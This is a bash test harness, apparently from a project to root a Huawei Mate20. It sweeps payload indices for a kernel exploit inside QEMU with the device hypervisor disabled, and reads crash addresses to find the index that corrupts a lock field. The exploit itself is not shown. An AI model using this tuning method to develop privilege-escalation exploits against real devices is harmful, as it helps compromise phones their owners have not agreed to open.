#!/bin/bash
# Sweep the payload index for the poison, using the corrected chain (pure
# userspace spin so the waiter frame survives).  A correct index shows up as a
# fault at dead0000dead0000 rather than -99/2.
ROOT=/home/fangqiyu/projects/mate20-root
for idx in "$@"; do
  fakeroot -- bash $ROOT/scripts/mk-initramfs.sh $ROOT/exploit/build/stamp_v2 >/dev/null 2>&1
  out=$ROOT/work/logs/v2_$idx.log
  TIMEOUT=120 timeout 130 ~/qemu-arm64/root/usr/bin/qemu-system-aarch64 -machine virt \
    -cpu cortex-a76 -smp 8 -m 2048 -kernel $ROOT/build/kout-arm64/arch/arm64/boot/Image \
    -initrd $ROOT/build/initramfs.cpio.gz \
    -append "console=ttyAMA0 earlycon=pl011,0x9000000 panic=1 hhee_enable=false glargs=$idx" \
    -nographic -no-reboot > "$out" 2>&1
  addr=$(grep -oE "virtual address [0-9a-f]+" "$out" | head -1 | awk '{print $3}')
  surv=$(grep -c "SURVIVED" "$out")
  printf 'idx %-6s fault=%-20s %s\n' "$idx" "${addr:-none}" \
    "$([ "$addr" = "dead0000dead0000" ] && echo '*** LOCK FIELD ***' || ([ "$surv" -gt 0 ] && echo 'survived' || echo 'other'))"
done
